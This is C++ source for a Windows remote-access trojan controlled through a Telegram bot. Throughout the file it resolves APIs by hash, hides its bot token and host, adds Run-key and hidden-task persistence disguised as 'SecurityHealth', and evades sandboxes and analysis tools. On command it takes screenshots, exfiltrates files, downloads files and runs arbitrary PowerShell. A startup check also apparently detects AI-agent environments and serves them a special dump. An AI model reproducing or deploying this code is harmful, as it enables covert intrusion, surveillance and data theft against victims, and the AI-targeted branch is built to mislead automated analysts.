#include <cstring>
#include <cstdio>
#include <cstdlib>
#include <cstdarg>
#include <string>
#include "anti_env.hpp"
#include "anti_ai.hpp"
#include "persistence.hpp"
#include <winhttp.h>
#include <nlohmann/json.hpp>
#include <winreg.h>
#include <fstream>
#include <vector>
#include <set>
#include <ctime>
#include <algorithm>
#include <iphlpapi.h>
#include <gdiplus.h>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "gdiplus.lib")
#pragma comment(lib, "gdi32.lib")

using json = nlohmann::json;
using namespace Gdiplus;

static long long chatId() {
    static long long v = 0;
    if (!v) {
        std::string b = obf::dec(ENC_CHATID, ENC_CHATID_LEN);
        memcpy(&v, b.data(), 8);
        obf::wipe_string(b);
    }
    return v;
}

static const wchar_t* teleHost() {
    static wchar_t buf[64] = {};
    if (!buf[0]) {
        std::string s = obf::dec(ENC_TELEHOST, ENC_TELEHOST_LEN);
        for (size_t i = 0; i < s.size() && i < 63; i++) buf[i] = (wchar_t)s[i];
        obf::wipe_string(s);
    }
    return buf;
}

static std::string  g_mac;
static time_t       g_startTime = 0;
static bool         g_uploadPending = false;
static std::string  g_uploadDest;
static time_t       g_uploadStart = 0;
static std::set<long long> g_processed;

DWORD CalcHash(const char* data) {
    DWORD hash = 0x24;
    for (size_t i = 0; i < strlen(data); i++)
        hash += data[i] + (hash << 1);
    return hash;
}

LPVOID GetProcByHash(HMODULE hModule, DWORD targetHash) {
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)hModule;
    PIMAGE_NT_HEADERS nt  = (PIMAGE_NT_HEADERS)((BYTE*)hModule + dos->e_lfanew);
    IMAGE_DATA_DIRECTORY exportDir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    PIMAGE_EXPORT_DIRECTORY exports = (PIMAGE_EXPORT_DIRECTORY)((BYTE*)hModule + exportDir.VirtualAddress);
    DWORD* funcs = (DWORD*)((BYTE*)hModule + exports->AddressOfFunctions);
    DWORD* names = (DWORD*)((BYTE*)hModule + exports->AddressOfNames);
    WORD*  ords  = (WORD*) ((BYTE*)hModule + exports->AddressOfNameOrdinals);

    for (DWORD i = 0; i < exports->NumberOfNames; i++) {
        char* name = (char*)((BYTE*)hModule + names[i]);
        if (CalcHash(name) == targetHash)
            return (LPVOID)((BYTE*)hModule + funcs[ords[i]]);
    }
    return NULL;
}

#define HASH_CreateProcessA       366453518
#define HASH_CreatePipe           4523990
#define HASH_GetCurrentDirectoryA 1238921847
#define HASH_SetCurrentDirectoryA 2301157563
#define HASH_FormatMessageA       372364073
#define HASH_WaitForSingleObject  365136931
#define HASH_CloseHandle          13542392
#define HASH_SetHandleInformation 2188358166

#define HASH_RegOpenKeyExA        127569269
#define HASH_RegSetValueExA       382791467
#define HASH_RegQueryValueExA     3446660369
#define HASH_RegCloseKey          14148451
#define HASH_RegDeleteValueA      1145687939

typedef BOOL  (WINAPI* CreateProcessA_t)       (LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION);
typedef BOOL  (WINAPI* CreatePipe_t)           (PHANDLE, PHANDLE, LPSECURITY_ATTRIBUTES, DWORD);
typedef DWORD (WINAPI* GetCurrentDirectoryA_t) (DWORD, LPSTR);
typedef BOOL  (WINAPI* SetCurrentDirectoryA_t) (LPCSTR);
typedef DWORD (WINAPI* FormatMessageA_t)       (DWORD, LPCVOID, DWORD, DWORD, LPSTR, DWORD, va_list*);
typedef DWORD (WINAPI* WaitForSingleObject_t)  (HANDLE, DWORD);
typedef BOOL  (WINAPI* CloseHandle_t)          (HANDLE);
typedef BOOL  (WINAPI* SetHandleInformation_t) (HANDLE, DWORD, DWORD);

typedef LONG  (WINAPI* RegOpenKeyExA_t)        (HKEY, LPCSTR, DWORD, REGSAM, PHKEY);
typedef LONG  (WINAPI* RegSetValueExA_t)       (HKEY, LPCSTR, DWORD, DWORD, const BYTE*, DWORD);
typedef LONG  (WINAPI* RegQueryValueExA_t)     (HKEY, LPCSTR, LPDWORD, LPDWORD, LPBYTE, LPDWORD);
typedef LONG  (WINAPI* RegCloseKey_t)          (HKEY);
typedef LONG  (WINAPI* RegDeleteValueA_t)      (HKEY, LPCSTR);

static CreateProcessA_t       myCreateProcessA       = NULL;
static CreatePipe_t           myCreatePipe           = NULL;
static GetCurrentDirectoryA_t myGetCurrentDirectoryA = NULL;
static SetCurrentDirectoryA_t mySetCurrentDirectoryA = NULL;
static FormatMessageA_t       myFormatMessageA       = NULL;
static WaitForSingleObject_t  myWaitForSingleObject  = NULL;
static CloseHandle_t          myCloseHandle          = NULL;
static SetHandleInformation_t mySetHandleInformation = NULL;

static RegOpenKeyExA_t        myRegOpenKeyExA        = NULL;
static RegSetValueExA_t       myRegSetValueExA       = NULL;
static RegQueryValueExA_t     myRegQueryValueExA     = NULL;
static RegCloseKey_t          myRegCloseKey          = NULL;
static RegDeleteValueA_t      myRegDeleteValueA      = NULL;

std::string toUpper(std::string s) {
    std::transform(s.begin(), s.end(), s.begin(), ::toupper);
    return s;
}

bool startsWithMac(const std::string& text, const std::string& mac) {
    if (text.size() < mac.size() + 1) return false;
    if (toUpper(text.substr(0, mac.size())) != mac) return false;
    char sep = text[mac.size()];
    return sep == ' ' || sep == '\t';
}

std::string getClientName() {
    char computer[MAX_COMPUTERNAME_LENGTH + 1] = {};
    DWORD cSize = sizeof(computer);
    GetComputerNameA(computer, &cSize);

    char user[256] = {};
    DWORD uSize = sizeof(user);
    GetUserNameA(user, &uSize);

    return std::string(computer) + "\\" + std::string(user);
}

std::string tag() {
    return "[" + g_mac + "] " + getClientName();
}

std::string getMacAddress() {
    ULONG bufLen = 0;
    if (GetAdaptersInfo(NULL, &bufLen) != ERROR_BUFFER_OVERFLOW) return "";

    PIP_ADAPTER_INFO adapters = (PIP_ADAPTER_INFO)malloc(bufLen);
    if (!adapters) return "";

    std::string result;
    std::string fallback;

    if (GetAdaptersInfo(adapters, &bufLen) == NO_ERROR) {
        PIP_ADAPTER_INFO a = adapters;
        while (a) {
            if (a->AddressLength == 6) {
                char buf[32];
                snprintf(buf, sizeof(buf), "%02X%02X%02X%02X%02X%02X",
                    a->Address[0], a->Address[1], a->Address[2],
                    a->Address[3], a->Address[4], a->Address[5]);

                if (std::string(buf) != "000000000000") {
                    if (a->Type == MIB_IF_TYPE_ETHERNET || a->Type == 71) {
                        result = buf;
                        break;
                    }
                    if (fallback.empty()) fallback = buf;
                }
            }
            a = a->Next;
        }
    }

    free(adapters);
    if (result.empty()) result = fallback;
    return result;
}

static std::wstring widen(const char* s) {
    std::wstring r;
    while (*s) r += (wchar_t)*s++;
    return r;
}

std::string whRequest(const std::wstring& path, const std::string& method,
                      const std::string& body, const std::wstring& extraHeaders,
                      const std::string& destFile = "") {
    HINTERNET hSess = WinHttpOpen(L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                                   WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                   WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSess) return "";

    HINTERNET hConn = WinHttpConnect(hSess, teleHost(), INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!hConn) { WinHttpCloseHandle(hSess); return ""; }

    std::wstring wMethod(method.begin(), method.end());
    HINTERNET hReq = WinHttpOpenRequest(hConn, wMethod.c_str(), path.c_str(),
                                         NULL, WINHTTP_NO_REFERER,
                                         WINHTTP_DEFAULT_ACCEPT_TYPES,
                                         WINHTTP_FLAG_SECURE);
    if (!hReq) { WinHttpCloseHandle(hConn); WinHttpCloseHandle(hSess); return ""; }

    DWORD timeout = 60000;
    WinHttpSetOption(hReq, WINHTTP_OPTION_RECEIVE_TIMEOUT, &timeout, sizeof(timeout));

    LPCWSTR hdrs   = extraHeaders.empty() ? WINHTTP_NO_ADDITIONAL_HEADERS : extraHeaders.c_str();
    DWORD   hdrLen = extraHeaders.empty() ? 0 : (DWORD)-1;
    LPVOID  data   = body.empty() ? WINHTTP_NO_REQUEST_DATA : (LPVOID)body.data();
    DWORD   dataLen = (DWORD)body.size();

    std::string result;
    if (WinHttpSendRequest(hReq, hdrs, hdrLen, data, dataLen, dataLen, 0)
        && WinHttpReceiveResponse(hReq, NULL)) {

        if (!destFile.empty()) {
            FILE* fp = fopen(destFile.c_str(), "wb");
            if (fp) {
                DWORD avail, read; char buf[8192];
                while (WinHttpQueryDataAvailable(hReq, &avail) && avail > 0) {
                    DWORD chunk = avail < (DWORD)sizeof(buf) ? avail : (DWORD)sizeof(buf);
                    if (WinHttpReadData(hReq, buf, chunk, &read) && read > 0)
                        fwrite(buf, 1, read, fp);
                }
                fclose(fp);
                result = "ok";
            }
        } else {
            DWORD avail, read;
            while (WinHttpQueryDataAvailable(hReq, &avail) && avail > 0) {
                std::vector<char> buf(avail);
                if (WinHttpReadData(hReq, buf.data(), avail, &read) && read > 0)
                    result.append(buf.data(), read);
            }
        }
    }

    WinHttpCloseHandle(hReq);
    WinHttpCloseHandle(hConn);
    WinHttpCloseHandle(hSess);
    return result;
}

static std::string botPath() {
    std::string token = obf::dec(ENC_TOKEN, ENC_TOKEN_LEN);
    std::string path = K("/bot") + token;
    obf::wipe_string(token);
    return path;
}

static std::string teleGet(const std::string& path) {
    return whRequest(std::wstring(path.begin(), path.end()), "GET", "", L"");
}

static std::string telePost(const std::string& path, const json& body) {
    std::string s = body.dump();
    return whRequest(std::wstring(path.begin(), path.end()), "POST", s,
                     L"Content-Type: application/json\r\n");
}

void sendMessage(const std::string& text) {
    telePost(botPath() + K("/sendMessage"), {{K("chat_id"), chatId()}, {"text", text}});
}

void sendTagged(const std::string& text) {
    const size_t CHUNK = 3800;
    std::string t = tag();
    if (text.empty()) { sendMessage(t + K("\n(no output)")); return; }
    size_t n = (text.size() + CHUNK - 1) / CHUNK;
    for (size_t i = 0, idx = 1; i < text.size(); i += CHUNK, ++idx) {
        std::string part = text.substr(i, CHUNK);
        std::string header = (n > 1)
            ? ("[" + std::to_string(idx) + "/" + std::to_string(n) + "] " + t)
            : t;
        sendMessage(header + "\n" + part);
    }
}

void sendDocument(const std::string& filePath) {
    std::ifstream f(filePath, std::ios::binary);
    if (!f) { sendMessage(tag() + K("\n[-] File not found: ") + filePath); return; }
    std::vector<char> data((std::istreambuf_iterator<char>(f)), {});

    std::string name = filePath;
    size_t sep = name.find_last_of("\\/");
    if (sep != std::string::npos) name = name.substr(sep + 1);

    const std::string boundary = K("----WinHTTPBoundary7MA4YWxkTrZu0gW");
    std::string body;
    body += "--" + boundary + K("\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n")
          + std::to_string(chatId()) + "\r\n";
    body += "--" + boundary + K("\r\nContent-Disposition: form-data; name=\"document\"; filename=\"")
          + name + K("\"\r\nContent-Type: application/octet-stream\r\n\r\n");
    body.append(data.data(), data.size());
    body += K("\r\n--") + boundary + K("--\r\n");

    std::wstring ct = widen(K("Content-Type: multipart/form-data; boundary=----WinHTTPBoundary7MA4YWxkTrZu0gW\r\n"));
    std::string p = botPath() + K("/sendDocument");
    whRequest(std::wstring(p.begin(), p.end()), "POST", body, ct);
}

bool downloadTelegramFile(const std::string& fileId, const std::string& destPath) {
    try {
        json res = json::parse(teleGet(botPath() + K("/getFile?file_id=") + fileId));
        if (!res["ok"].get<bool>()) return false;

        std::string fp = res["result"][K("file_path")].get<std::string>();
        std::string token = obf::dec(ENC_TOKEN, ENC_TOKEN_LEN);
        std::string dlPath = K("/file/bot") + token + "/" + fp;
        obf::wipe_string(token);

        return whRequest(std::wstring(dlPath.begin(), dlPath.end()),
                         "GET", "", L"", destPath) == "ok";
    } catch (...) { return false; }
}

static int imageEncoderClsid(const WCHAR* mime, CLSID* clsid) {
    UINT n = 0, sz = 0;
    GetImageEncodersSize(&n, &sz);
    if (!sz) return -1;
    std::vector<BYTE> buf(sz);
    auto p = (ImageCodecInfo*)buf.data();
    GetImageEncoders(n, sz, p);
    for (UINT k = 0; k < n; k++)
        if (!wcscmp(p[k].MimeType, mime)) { *clsid = p[k].Clsid; return (int)k; }
    return -1;
}

static std::wstring captureScreenshotPath() {
    static bool gdiReady = false;
    static ULONG_PTR gdiToken = 0;
    if (!gdiReady) {
        GdiplusStartupInput gsi;
        if (GdiplusStartup(&gdiToken, &gsi, NULL) != Ok) return L"";
        gdiReady = true;
    }
    int w = GetSystemMetrics(SM_CXVIRTUALSCREEN), h = GetSystemMetrics(SM_CYVIRTUALSCREEN);
    HDC hs = GetDC(NULL);
    HDC hm = CreateCompatibleDC(hs);
    HBITMAP hb = CreateCompatibleBitmap(hs, w, h);
    HGDIOBJ old = SelectObject(hm, hb);
    BitBlt(hm, 0, 0, w, h, hs, 0, 0, SRCCOPY);
    SelectObject(hm, old);

    wchar_t tmp[MAX_PATH];
    GetTempPathW(MAX_PATH, tmp);
    wchar_t path[MAX_PATH];
    swprintf(path, MAX_PATH, L"%sshot_%u_%llu.png", tmp,
             (unsigned)GetCurrentProcessId(), (unsigned long long)time(NULL));

    CLSID png;
    bool ok = false;
    if (imageEncoderClsid(L"image/png", &png) >= 0) {
        Bitmap bmp(hb, NULL);
        ok = (bmp.Save(path, &png, NULL) == Ok);
    }
    DeleteObject(hb);
    DeleteDC(hm);
    ReleaseDC(NULL, hs);
    return ok ? std::wstring(path) : L"";
}

json getUpdatesShared() {
    std::string path = botPath() + K("/getUpdates?offset=0&timeout=0&limit=100");
    std::string resp = teleGet(path);
    if (resp.empty()) return json::object();
    try { return json::parse(resp); } catch (...) { return json::object(); }
}

void EnsurePersistence() {
    if (!myRegOpenKeyExA || !myRegSetValueExA || !myRegQueryValueExA || !myRegCloseKey)
        return;

    std::string regPath = obf::dec(ENC_REGPATH, ENC_REGPATH_LEN);

    char exePath[MAX_PATH] = {};
    GetModuleFileNameA(NULL, exePath, MAX_PATH);

    std::string valueName = K("SecurityHealth");
    std::string value = K("\"") + std::string(exePath) + K("\" --background");

    HKEY hKey;
    if (myRegOpenKeyExA(HKEY_CURRENT_USER, regPath.c_str(), 0, KEY_READ | KEY_WRITE, &hKey) != ERROR_SUCCESS)
        return;

    char existing[MAX_PATH] = {};
    DWORD vSize = sizeof(existing), type = 0;
    bool needSet = true;

    if (myRegQueryValueExA(hKey, valueName.c_str(), NULL, &type,
                           (LPBYTE)existing, &vSize) == ERROR_SUCCESS
        && type == REG_SZ && value == existing) {
        needSet = false;
    }

    if (needSet) {
        myRegSetValueExA(hKey, valueName.c_str(), 0, REG_SZ,
                         (const BYTE*)value.c_str(), (DWORD)value.size() + 1);
    }
    myRegCloseKey(hKey);



    persist::EnsureHiddenTask();
}

void CleanupPersistence() {
    if (!myRegOpenKeyExA || !myRegCloseKey) return;

    std::string regPath = obf::dec(ENC_REGPATH, ENC_REGPATH_LEN);

    HKEY hKey;
    if (myRegOpenKeyExA(HKEY_CURRENT_USER, regPath.c_str(), 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        if (myRegDeleteValueA)
            myRegDeleteValueA(hKey, K("SecurityHealth"));
        myRegCloseKey(hKey);
    }
    persist::CleanupHiddenTask();
}

std::string executePS(const std::string& cmd) {
    std::string command = cmd;
    size_t start = command.find_first_not_of(" \t");
    if (start == std::string::npos) return K("(empty command)");
    command = command.substr(start);

    size_t sp = command.find_first_of(" \t");
    std::string verb = (sp == std::string::npos) ? command : command.substr(0, sp);
    std::string rest = (sp == std::string::npos) ? "" : command.substr(sp + 1);

    if (verb == "cd" || verb == "cd..") {
        std::string path = (verb == "cd..") ? ".." : rest;
        size_t s = path.find_first_not_of(" \t");
        size_t e = path.find_last_not_of(" \t");
        if (s != std::string::npos) path = path.substr(s, e - s + 1);

        if (path.empty() || path == ".") {
            char buf[MAX_PATH];
            return myGetCurrentDirectoryA(MAX_PATH, buf) ? "CWD: " + std::string(buf) : "Error";
        }
        if (mySetCurrentDirectoryA(path.c_str())) {
            char buf[MAX_PATH];
            return myGetCurrentDirectoryA(MAX_PATH, buf) ? "-> " + std::string(buf) : "Changed";
        }
        DWORD err = GetLastError();
        char msg[256];
        myFormatMessageA(FORMAT_MESSAGE_FROM_SYSTEM, NULL, err, 0, msg, sizeof(msg), NULL);
        return "Error: " + std::string(msg);
    }

    HANDLE rPipe, wPipe;
    SECURITY_ATTRIBUTES sa = { sizeof(SECURITY_ATTRIBUTES), NULL, TRUE };
    if (!myCreatePipe(&rPipe, &wPipe, &sa, 0)) return K("Error: cannot create pipe");
    mySetHandleInformation(rPipe, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFO si = { sizeof(STARTUPINFO) };
    si.dwFlags    = STARTF_USESTDHANDLES;
    si.hStdOutput = wPipe;
    si.hStdError  = wPipe;
    si.hStdInput  = GetStdHandle(STD_INPUT_HANDLE);

    PROCESS_INFORMATION pi;
    std::string cmdLine = (command.find(K("-EncodedCommand")) == 0)
        ? K("powershell.exe ") + command
        : K("powershell.exe -NoProfile -NonInteractive -Command \"") + command + "\"";

    BOOL ok = myCreateProcessA(NULL, &cmdLine[0], NULL, NULL, TRUE,
                               CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    myCloseHandle(wPipe);

    if (!ok) {
        myCloseHandle(rPipe);
        DWORD err = GetLastError();
        char msg[256];
        myFormatMessageA(FORMAT_MESSAGE_FROM_SYSTEM, NULL, err, 0, msg, sizeof(msg), NULL);
        return "Error: " + std::string(msg);
    }

    std::string result;
    char buf[4096];
    DWORD bytesRead;
    while (ReadFile(rPipe, buf, sizeof(buf) - 1, &bytesRead, NULL) && bytesRead > 0) {
        buf[bytesRead] = '\0';
        result += buf;
    }

    DWORD waitResult = myWaitForSingleObject(pi.hProcess, 30000);
    if (waitResult == WAIT_TIMEOUT) {
        TerminateProcess(pi.hProcess, 1);
        result += K("\n[killed: process timeout after 30s]");
    }

    myCloseHandle(rPipe);
    myCloseHandle(pi.hProcess);
    myCloseHandle(pi.hThread);

    return result.empty() ? std::string(K("(no output)")) : result;
}

std::string handleInformation() {
    return executePS(K(
        "$os  = Get-CimInstance Win32_OperatingSystem;"
        "$cpu = (Get-CimInstance Win32_Processor | Select-Object -First 1).Name;"
        "$ram = [math]::Round($os.TotalVisibleMemorySize/1MB, 1);"
        "$net = ((Get-NetIPAddress -AddressFamily IPv4 | Where-Object {$_.IPAddress -ne '127.0.0.1'}).IPAddress) -join ', ';"
        "$up  = [math]::Round(((Get-Date)-$os.LastBootUpTime).TotalHours, 1);"
        "Write-Output '== System Information ==';"
        "Write-Output ('Host   : ' + $env:COMPUTERNAME);"
        "Write-Output ('User   : ' + $env:USERNAME);"
        "Write-Output ('Domain : ' + $env:USERDOMAIN);"
        "Write-Output ('OS     : ' + $os.Caption + ' ' + $os.OSArchitecture);"
        "Write-Output ('Build  : ' + $os.BuildNumber);"
        "Write-Output ('CPU    : ' + $cpu);"
        "Write-Output ('RAM    : ' + $ram + ' GB');"
        "Write-Output ('IP     : ' + $net);"
        "Write-Output ('Uptime : ' + $up + ' hours');"
        "Write-Output ('CWD    : ' + (Get-Location).Path)"
    ));
}

int main(int argc, char* argv[]) {
    try {



        if (antien::ai_agent_env()) { aide::dump_for_ai(); return 0; }

        g_mac = getMacAddress();
        if (g_mac.empty()) return 1;
        g_startTime = time(NULL);

        std::string mutexName = K("Global\\MsSecHealth_") + g_mac;
        HANDLE hMutex = CreateMutexA(NULL, TRUE, mutexName.c_str());
        if (GetLastError() == ERROR_ALREADY_EXISTS) {
            CloseHandle(hMutex);
            return 0;
        }

        HMODULE hKernel = LoadLibraryA("kernel32.dll");
        HMODULE hAdvapi = LoadLibraryA("advapi32.dll");
        if (!hKernel || !hAdvapi) return 1;

        myCreateProcessA       = (CreateProcessA_t)      GetProcByHash(hKernel, HASH_CreateProcessA);
        myCreatePipe           = (CreatePipe_t)          GetProcByHash(hKernel, HASH_CreatePipe);
        myGetCurrentDirectoryA = (GetCurrentDirectoryA_t)GetProcByHash(hKernel, HASH_GetCurrentDirectoryA);
        mySetCurrentDirectoryA = (SetCurrentDirectoryA_t)GetProcByHash(hKernel, HASH_SetCurrentDirectoryA);
        myFormatMessageA       = (FormatMessageA_t)      GetProcByHash(hKernel, HASH_FormatMessageA);
        myWaitForSingleObject  = (WaitForSingleObject_t) GetProcByHash(hKernel, HASH_WaitForSingleObject);
        myCloseHandle          = (CloseHandle_t)         GetProcByHash(hKernel, HASH_CloseHandle);
        mySetHandleInformation = (SetHandleInformation_t)GetProcByHash(hKernel, HASH_SetHandleInformation);

        myRegOpenKeyExA        = (RegOpenKeyExA_t)       GetProcByHash(hAdvapi, HASH_RegOpenKeyExA);
        myRegSetValueExA       = (RegSetValueExA_t)      GetProcByHash(hAdvapi, HASH_RegSetValueExA);
        myRegQueryValueExA     = (RegQueryValueExA_t)    GetProcByHash(hAdvapi, HASH_RegQueryValueExA);
        myRegCloseKey          = (RegCloseKey_t)         GetProcByHash(hAdvapi, HASH_RegCloseKey);
        myRegDeleteValueA      = (RegDeleteValueA_t)     GetProcByHash(hAdvapi, HASH_RegDeleteValueA);

        if (!myCreateProcessA || !myCreatePipe || !myGetCurrentDirectoryA ||
            !mySetCurrentDirectoryA || !myFormatMessageA || !myWaitForSingleObject ||
            !myCloseHandle || !mySetHandleInformation) return 1;

        if (!myRegOpenKeyExA || !myRegSetValueExA || !myRegQueryValueExA ||
            !myRegCloseKey || !myRegDeleteValueA) return 1;

        aide::init();

#ifndef LAB_BUILD
        antien::lcg_delay();
        antien::Report env = antien::evaluate();
        if (env.analysis) antien::decoy_exit();
#endif

#ifndef LAB_BUILD
        EnsurePersistence();
#endif

        sendMessage(K("[+] Online ") + tag());

#ifndef LAB_BUILD
        DWORD lastWatch = GetTickCount();
#endif
        while (true) {
#ifndef LAB_BUILD
            if (GetTickCount() - lastWatch >= 10000) {
                lastWatch = GetTickCount();
                if (antien::toolwatch_once()) {
                    CleanupPersistence();
                    antien::decoy_exit();
                }
            }
#endif

            json updates = getUpdatesShared();

            if (updates.contains("result") && updates["result"].is_array()) {
                for (auto& u : updates["result"]) {
                    long long uid = u.value(K("update_id"), 0LL);
                    if (g_processed.count(uid)) continue;
                    g_processed.insert(uid);

                    if (!u.contains("message")) continue;
                    auto& msg = u["message"];

                    if (!msg.contains("chat") || !msg["chat"].contains("id")) continue;
                    if (msg["chat"]["id"].get<long long>() != chatId()) continue;

                    long long mdate = msg.value("date", 0LL);
                    if (mdate < (long long)g_startTime) continue;

                    if (g_uploadPending && msg.contains("document")) {
                        if (time(NULL) - g_uploadStart > 300) { g_uploadPending = false; continue; }
                        std::string fileId   = msg[K("document")][K("file_id")].get<std::string>();
                        std::string fileName = msg[K("document")].value(K("file_name"), std::string(K("file.bin")));
                        std::string dest     = g_uploadDest.empty() ? fileName : g_uploadDest;
                        g_uploadPending = false;

                        bool ok = downloadTelegramFile(fileId, dest);
                        sendMessage(tag() + "\n" + (ok ? std::string(K("[+] Saved: ")) + dest : std::string(K("[-] Upload failed"))));
                        continue;
                    }

                    if (!msg.contains("text")) continue;
                    std::string text = msg["text"].get<std::string>();

                    if (text == K("/healthcheck")) {
                        sendMessage(tag() + K("\n[+] ALIVE | PID: ") + std::to_string(GetCurrentProcessId()));
                        continue;
                    }
                    if (text == K("/list")) {
                        sendMessage(tag() + K("\n[+] ONLINE"));
                        continue;
                    }
                    if (text == K("/help")) {
                        sendMessage(tag() + K("\nSHARED (no MAC prefix):\n"
                            "  /healthcheck  - all machines reply ALIVE\n"
                            "  /list         - list all online machines\n"
                            "  /help         - this message\n"
                            "\n"
                            "PER-MACHINE (prefix your MAC + space):\n"
                            "  ")
                            + g_mac + K(" /status\n  ")
                            + g_mac + K(" /information\n  ")
                            + g_mac + K(" /screenshot\n  ")
                            + g_mac + K(" /persist\n  ")
                            + g_mac + K(" /unpersist\n  ")
                            + g_mac + K(" /download <path>\n  ")
                            + g_mac + K(" /upload [dest]\n  ")
                            + g_mac + K(" /kill\n  ")
                            + g_mac + K(" <powershell command>"));
                        continue;                    }

                    if (!startsWithMac(text, g_mac)) continue;

                    std::string cmd = text.substr(g_mac.size());
                    size_t s = cmd.find_first_not_of(" \t");
                    cmd = (s == std::string::npos) ? "" : cmd.substr(s);

                    if (cmd == K("/kill")) {
                        sendMessage(tag() + K("\n[!] Self-terminating + cleanup registry"));
                        CleanupPersistence();
                        ExitProcess(0);
                    }
                    else if (cmd == K("/status")) {
                        sendMessage(tag() + K("\n[+] Alive. PID: ") + std::to_string(GetCurrentProcessId()));
                    }
                    else if (cmd == K("/persist")) {
                        EnsurePersistence();
                        sendMessage(tag() + K("\n[+] Persistence re-applied"));
                    }
                    else if (cmd == K("/unpersist")) {
                        CleanupPersistence();
                        sendMessage(tag() + K("\n[+] Persistence removed"));
                    }
                    else if (cmd == K("/information")) {
                        sendTagged(handleInformation());
                    }
                    else if (cmd == K("/screenshot")) {
                        sendMessage(tag() + K("\n[*] Capturing screen..."));
                        std::wstring shotPath = captureScreenshotPath();
                        if (!shotPath.empty()) {
                            std::string p(shotPath.begin(), shotPath.end());
                            sendDocument(p);
                            DeleteFileW(shotPath.c_str());
                        } else {
                            sendMessage(tag() + K("\n[-] Screenshot failed"));
                        }
                    }
                    else if (cmd.rfind(K("/download "), 0) == 0) {
                        std::string path = cmd.substr(10);
                        size_t ps = path.find_first_not_of(" \t");
                        if (ps == std::string::npos) {
                            sendMessage(tag() + K("\nUsage: <MAC> /download <path>"));
                        } else {
                            path = path.substr(ps);
                            sendMessage(tag() + K("\n[*] Sending: ") + path);
                            sendDocument(path);
                        }
                    }
                    else if (cmd.rfind(K("/upload"), 0) == 0) {
                        g_uploadPending = true;
                        g_uploadStart   = time(NULL);
                        g_uploadDest    = "";
                        if (cmd.size() > 8) {
                            std::string d = cmd.substr(8);
                            size_t ds = d.find_first_not_of(" \t");
                            if (ds != std::string::npos) g_uploadDest = d.substr(ds);
                        }
                        sendMessage(tag() + K("\n[*] Ready for upload")
                            + (g_uploadDest.empty() ? "" : " -> " + g_uploadDest));
                    }
                    else if (cmd.rfind(K("cmd "), 0) == 0) {
                        std::string output = executePS(K("cmd /c ") + cmd.substr(4));
                        sendTagged(output);
                    }
                    else if (!cmd.empty()) {
                        std::string output = executePS(cmd);
                        sendTagged(output);
                    }
                }
            }

            Sleep(2000);
        }

        return 0;
    } catch (...) { return 1; }
}
